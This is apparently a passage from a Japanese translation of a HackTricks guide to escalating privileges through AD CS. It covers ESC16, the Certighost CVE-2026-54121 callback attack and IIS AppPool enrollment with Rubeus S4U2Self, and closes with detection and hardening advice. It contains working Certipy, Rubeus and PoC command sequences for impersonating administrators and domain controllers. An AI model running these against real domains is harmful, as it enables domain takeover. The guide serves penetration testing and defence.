**ESC16（szOID_NTDS_CA_SECURITY_EXT 拡張機能の欠落による権限昇格）** は、CA 全体で **szOID_NTDS_CA_SECURITY_EXT** SID 拡張機能が抑制されていることを示します。これは構成上の指標であり、証明書が別のアカウントとして認証できることの証明ではありません。なりすましには、関連するアカウント属性またはマッピングの制御、登録可能なクライアント認証テンプレート、および実際のドメイン コントローラーまたはサービスが受け入れる証明書マッピング経路も必要です。完全適用モードのパッチ適用済み KDC は、別の強力なマッピングがない限り、SID 拡張機能を含まない証明書を拒否します。以下の UPN のみを使用する Kerberos 手順は、弱いマッピングを引き続き受け入れる古い KDC または互換モードの KDC に適用されます。[Microsoft の証明書マッピングと適用に関するガイダンス](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)を参照してください。

詳細な原則については、こちらの記事も参照してください。https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>悪用

以下の UPN のみを使用する Kerberos の歴史的な例は、[Certipy の ESC16 ドキュメント](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally)に基づいています。生成された弱いマッピングを引き続き受け入れる KDC が必要です。`StrongCertificateBindingEnforcement=1` は、2025 年 9 月 9 日の Windows セキュリティ更新プログラム以降、サポートされる回避策ではありません。<sup>[[14]](#references)</sup>

Active Directory 証明書サービス（AD CS）環境が**ESC16**に対して脆弱かどうかを特定するには

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**ステップ 1：被害者アカウントの初期 UPN を読み取ります（任意：復元用）。**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**ステップ 2：被害者アカウントの UPN を、対象の管理者の `sAMAccountName` に更新します。**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**ステップ 3：（必要な場合）「被害者」アカウントの資格情報を取得します（例：Shadow Credentials 経由）。**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**ステップ 4：ESC16 が設定された CA 上で、「被害者」ユーザーとして、そのアカウントが登録可能なクライアント認証テンプレート（例：「User」）から証明書を要求します。** CA は発行する証明書から SID セキュリティ拡張機能を省略しますが、ただし、これだけでは使用可能な認証マッピングが確立されたことにはなりません。Kerberos 資格情報キャッシュの環境変数を設定します（シェル コマンド）：

```bash
export KRB5CCNAME=victim.ccache
```

次に証明書を要求します。

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**手順 5: 「victim」アカウントの UPN を元に戻します。**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**手順 6: この弱いマッピングを受け入れる旧バージョンまたは互換モードの KDC で、対象の管理者として認証します。**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>不正な LDAP/LSA チェイスによるコールバック ID の置換（Certighost / CVE-2026-54121）

### <span class="translation-source-anchor" id="explanation-18"></span>解説

**Certighost** は、CA が要求者指定のリクエスト属性を信頼し、発行する証明書に含める ID を解決する **AD CS 登録チェイス／コールバック経路**を悪用します。公開 PoC の細工されたリクエストには、次の値が含まれています。<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: CA が接続する、攻撃者が制御するホスト／IP
- **`rmd`**: なりすます対象の **ドメインコントローラーの DNS 名**

CA がこのチェイスをたどると、攻撃者に **SMB/LSA (`445`)** および **LDAP (`389`)** 経由で接続します。攻撃者は**実在するコンピューターアカウント**（通常は既定の **`ms-DS-MachineAccountQuota`** を利用して作成）を使い、コールバックセッションを有効なドメインプリンシパルとして認証させます。しかし、不正なサービスは代わりに**対象 DC**の ID 属性を返します。

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

CA が**返された ID を認証済みのコールバックプリンシパルに暗号学的に結び付けていない**場合、セッションが攻撃者の制御するコンピューターアカウントとして認証されているにもかかわらず、**ドメインコントローラー**の証明書を発行する可能性があります。この点で、このバグは概念的に**Certifried**とは異なります。`dNSHostName` などの AD 属性を書き換えるのではなく、攻撃者は**CA のコールバック時の ID 解決中に ID データを差し替えます**。<sup>[[2]](#references)</sup>

**有用な前提条件:**

- 低い権限の**ドメイン資格情報**
- **コンピューターアカウントを作成または再利用する**能力
- **CA** から攻撃者が制御する **ポート `389` および `445`** へのネットワーク到達性
- 脆弱な／未修正の CA リクエスト経路（Microsoft の **2026 年 7 月 14 日**の更新では、**`cdc` の DC 検証**と**解決された SID との比較**が追加されました）

生成された **`.pfx`** は **PKINIT** に使用でき、**`.ccache`** を生成し、公開 PoC の手順では**対象 DC の NT ハッシュ**も取得できます。これは通常、**ドメイン全体の完全な侵害**に十分です。

### <span class="translation-source-anchor" id="abuse-9"></span>悪用

公開 PoC は一連の手順全体を自動化します。<sup>[[1]](#references)</sup>

1. 攻撃者が制御する**コンピューターアカウント**を作成または再利用します。
2. `389` および `445` で**不正な LDAP と SMB/LSA リスナー**を起動します。
3. 攻撃者が制御する **`cdc`** 属性と、標的の **`rmd`** 属性を含む証明書要求を送信します。
4. 不正なリスナーへの認証では、CAに制御下のマシンアカウントとして認証させ、IDの照会には**標的DC**の属性を返します。
5. CA署名済みの**DC証明書**を受け取り、それを**PKINIT**に使用します。

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

PoCで役立つ実行時フラグ：

- `--listener <ip>`：`cdc`で通知するコールバックIPを明示的に指定する
- `--computer-name <NAME$>`：新しいマシンアカウントを作成せず、既存のマシンアカウントを再利用する

**運用上の注意：**

- **root**が必要です。**特権ポート**の`389`および`445`にバインドするためです。
- 悪用に成功すると、ローカルに**DC `.pfx`** と**Kerberos `.ccache`** が書き込まれます。
- 証明書は**ドメインコントローラーのアカウント**にマッピングされるため、その後の操作には**証明書ベースのKerberos認証**、**DCSync**、復元した**マシンのNTハッシュ**の再利用などが含まれます。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>IIS AppPoolから同一ホストのAdministratorへのマシン登録

`ApplicationPoolIdentity`として実行されるIISプールは、ネットワークリソースへの外部アクセスに、ホストの**コンピューターアカウント**を使用します。したがって、`IIS AppPool\<POOL>`としてのコード実行では、ローカルトークンの権限は低いままですが、CAに`HOST$`として認証させるAD CS要求を送信できます。これは外向きのID遷移であり、トークン偽装でも、Potato系のローカル権限昇格でもありません。<sup>[[19]](#references)[[20]](#references)</sup>

この手順には、ドメイン参加済みのIISホスト、RPC経由で到達可能なEnterprise CA、コンピューターに登録権限のある公開済みマシン認証テンプレート、PKINITのサポート、およびKDC/SMBへの到達性が必要です。カスタムプールIDを設定すると外向きのプリンシパルが変わるため、`HOST$`と決めつける前に、プールが実際に`ApplicationPoolIdentity`を使っていることを確認してください。<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>攻撃者が制御する鍵を使った登録

鍵ペアとCSRはIISサーバー以外で生成し、秘密鍵を保管します。侵害したワーカーから送信するのは**CSRのみ**です。[Certi-Bhai ASPX PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)は`CertificateAuthority.Request`をインスタンス化し、`CertificateTemplate:Machine`を設定して`ICertRequest::Submit`を呼び出し、発行された証明書を返します。CA構成文字列`CAHOST\CA-NAME`を使用します。通常の`Machine`テンプレートではADからサブジェクトが構築されるため、要求者がサブジェクト/SANデータを指定する必要はありません。<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

返された証明書を**対応する保管済みの鍵**と組み合わせます。`certutil -MergePFX machine_cert.cer machine_cert.pfx`が機能するのは、Windowsが証明書をアクセス可能な秘密鍵にすでに関連付けられる場合に限られます。PEMファイルが別々の場合は、PKCS#12を明示的に作成します：<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

PFXをPKINITに使用し、返されたコンピューターTGTはすぐに注入せず、Base64形式で保持します：<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Selfと同一ホスト上のサービス置換

S4U2Selfにより、サービスは別のユーザーの認可データを含む、自分自身**宛て**のチケットを取得できます。コンピューターのTGTを使うと、Rubeusは特権ユーザー用のチケットを要求し、返されたKRB-CRED内のサービス名をCIFSに書き換えて、インジェクトできます。これはローカルな「自分自身への委任」プリミティブです。S4U2Proxyも`msDS-AllowedToDelegateTo`エントリも必要ありません。<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

置き換えたチケットを使用できるのは、**同じコンピューターアカウント／キー**上のサービス（ここでは`HOST`上のCIFS）に限られます。他のドメインマシンでも使える、再利用可能なAdministratorチケットではありません。また、実証されているのはAdministratorとしての特権付きSMB／ファイルシステムアクセスです。ローカルの`NT AUTHORITY\SYSTEM`プロセスを取得するには、別途リモート実行の手順が必要です。<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>検知と強化

- CA上で、Certification Servicesのイベント**4886**（要求受信）と**4887**（発行）を関連付け、IISサーバーアカウントによる予期しない`Machine`テンプレート要求を検出します。<sup>[[19]](#references)[[24]](#references)</sup>
- DCでは、証明書による事前認証が使われると、イベント**4768**に証明書フィールドが含まれます。Webサーバーアカウントによる通常と異なるPKINIT TGT要求にアラートを設定します。続いて、特権を持つ偽装対象のIDと同じホストが関与する**4769**要求を確認します。Rubeusの`/altservice`はクライアント側でKRB-CREDのサービス名を書き換えるため、DC側の4769サービス名が`cifs`であることを必須条件にしないでください。<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- `w3wp.exe`によるCA RPCエンドポイントへの接続、予期しないASPXファイルの作成、Kerberos認証を使った管理共有へのアクセス、シークレット窃取活動を捜索します。可能な場合は、アプリケーション層からCA RPC／KDC／SMBへのアクセスを制限し、運用上不要なコンピューター登録権限やマシン認証テンプレートを削除します。<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>受動態で解説する、証明書を利用したフォレスト侵害

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>侵害されたCAによるフォレスト信頼の破壊

**フォレスト間登録**の構成は、比較的簡単に行えるようになっています。リソースフォレストの**ルートCA証明書**は、管理者によってアカウントフォレストに**公開され**、リソースフォレストの**エンタープライズCA**証明書は、各アカウントフォレストの`NTAuthCertificates`およびAIAコンテナーに**追加されます**。つまり、この構成では、リソースフォレストの**CAに、そのCAがPKIを管理する他のすべてのフォレストに対する完全な制御権が与えられます**。このCAが**攻撃者に侵害された**場合、リソースフォレストとアカウントフォレストのすべてのユーザーの証明書を**攻撃者が偽造できる**ため、フォレストのセキュリティ境界が破られる可能性があります。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>外部プリンシパルに付与された登録権限

複数のフォレストがある環境では、**証明書テンプレートを公開し**、**Authenticated Usersまたは外部プリンシパル**（エンタープライズCAが属するフォレスト外のユーザー／グループ）に**登録および編集権限**を許可するエンタープライズCAに注意が必要です。\
信頼関係を越えて認証が行われると、ADによって**Authenticated Users SID**がユーザーのトークンに追加されます。したがって、ドメインに**Authenticated Usersに登録権限を許可する**テンプレートを持つエンタープライズCAがある場合、別のフォレストのユーザーがそのテンプレートに**登録できる可能性があります**。同様に、テンプレートによって**外部プリンシパルに登録権限が明示的に付与されている**場合、**フォレスト間のアクセス制御関係が形成され**、あるフォレストのプリンシパルが別のフォレストのテンプレートに**登録できる**ようになります。

どちらのシナリオでも、あるフォレストから別のフォレストへの**攻撃対象領域の拡大**につながります。証明書テンプレートの設定を悪用すると、攻撃者が外部ドメインで追加の権限を取得できる可能性があります。<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [aniqfakhrul/CVE-2026-54121 PoC リポジトリ](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Certighost 技術分析](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – SpecterOps ブログ](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned: Active Directory 証明書サービスの悪用](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9、ESC10、BloodHound GUI、新しい認証・要求メソッドなど](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – シャドウ資格情報: Key Trust アカウントマッピングを悪用したアカウント乗っ取り](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Enhanced Key の（誤）使用にまつわる物語](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – RPC 経由での AD 証明書サービスへのリレー](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: YubiHSM を使用した ADCS CA へのシェルアクセス](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – ADCS ESC13 の悪用手法](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – ADCS ESC14 の悪用手法](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Certipy Wiki – 権限昇格（ESC1～ESC17）](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: AD CS の単なる別の ESC ではない](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: 設定ミスと悪用](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – 「Delegate 2 Thyself」を再検討する](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – IIS AD CS 登録の PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – AD CS RPC エンドポイントを介した IIS AppPool からの権限昇格](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – アプリケーションプール ID](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Microsoft オープン仕様 – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – pkcs12 コマンド](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – 監査証明書サービス](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – イベント 4768: Kerberos 認証チケットが要求されました](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – イベント 4769: Kerberos サービスチケットが要求されました](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – AD CS PowerShell 悪用ツールキット](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
